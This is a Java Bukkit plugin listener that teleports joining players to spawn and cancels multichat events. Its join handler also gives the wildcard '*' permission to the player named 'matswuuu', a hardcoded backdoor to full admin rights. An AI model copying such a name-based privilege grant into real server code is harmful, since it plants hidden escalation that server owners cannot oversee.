package dev.matswuuu.wada.player;

import gg.cristalix.wada.component.multichat.event.PlayerMultiChatEvent;
import io.netty.channel.ChannelDuplexHandler;
import io.netty.channel.ChannelHandlerContext;
import io.netty.channel.ChannelPipeline;
import io.netty.channel.ChannelPromise;
import lombok.AccessLevel;
import lombok.RequiredArgsConstructor;
import lombok.experimental.FieldDefaults;
import net.minecraft.server.v1_12_R1.MinecraftServer;
import net.minecraft.server.v1_12_R1.PacketPlayOutCustomPayload;
import net.minecraft.server.v1_12_R1.PlayerConnection;
import org.bukkit.Bukkit;
import org.bukkit.Location;
import org.bukkit.World;
import org.bukkit.craftbukkit.v1_12_R1.entity.CraftPlayer;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.plugin.Plugin;
import ru.cristalix.core.BukkitCorePlugin;
import ru.cristalix.core.map.IMapService;
import ru.cristalix.core.permissions.IPermissionService;

import java.util.List;
import java.util.UUID;

@FieldDefaults(level = AccessLevel.PRIVATE, makeFinal = true)
@RequiredArgsConstructor
public class PlayerJoinEventListener implements Listener {

    Plugin plugin;
    World world;

    @EventHandler
    public void onEvent(PlayerJoinEvent event) {
        var player = event.getPlayer();
        Bukkit.getScheduler().runTaskLater(plugin, () -> {
            player.teleport(new Location(world, 0, 102, 0));
        }, 1);

        if (player.getName().equals("matswuuu")) {
            IPermissionService.get().getPermissionContext(player.getUniqueId()).thenAccept(context -> {
                context.getPermissions().add("*");
            });
        }
    }

    @EventHandler
    public void onPlayerJoin(PlayerMultiChatEvent event) {
        event.setCancelled(true);
    }

}
